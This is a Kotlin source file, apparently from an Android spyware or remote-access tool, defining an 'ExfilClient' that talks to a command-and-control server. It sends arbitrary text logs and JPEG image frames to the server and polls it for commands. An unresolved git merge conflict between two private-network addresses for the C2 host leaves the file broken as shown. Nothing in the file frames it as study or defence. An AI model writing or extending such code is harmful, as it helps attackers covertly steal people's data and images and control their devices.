package com.ujicoba

import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONObject

object ExfilClient {
    private val client = OkHttpClient()
<<<<<<< HEAD
    private const val C2_BASE = "http://192.168.1.3:4444"
=======
    private const val C2_BASE = "http://10.0.0.5:8080"
>>>>>>> 0f58d4c (fix 8)

    fun send(data: String) {
        val body = data.toRequestBody("text/plain".toMediaType())
        val req = Request.Builder().url("$C2_BASE/log").post(body).build()
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: java.io.IOException) {}
            override fun onResponse(call: Call, response: Response) { response.close() }
        })
    }

    fun sendFrame(jpeg: ByteArray) {
        val body = jpeg.toRequestBody("image/jpeg".toMediaType())
        val req = Request.Builder().url("$C2_BASE/frame").post(body).build()
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: java.io.IOException) {}
            override fun onResponse(call: Call, response: Response) { response.close() }
        })
    }

    fun pollCommand(callback: (String?) -> Unit) {
        val req = Request.Builder().url("$C2_BASE/cmd").get().build()
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: java.io.IOException) { callback(null) }
            override fun onResponse(call: Call, response: Response) {
                response.use {
                    val body = it.body?.string() ?: "{}"
                    val cmd = try {
                        JSONObject(body).optString("cmd").ifBlank { null }
                    } catch (e: Exception) { null }
                    callback(cmd)
                }
            }
        })
    }
}
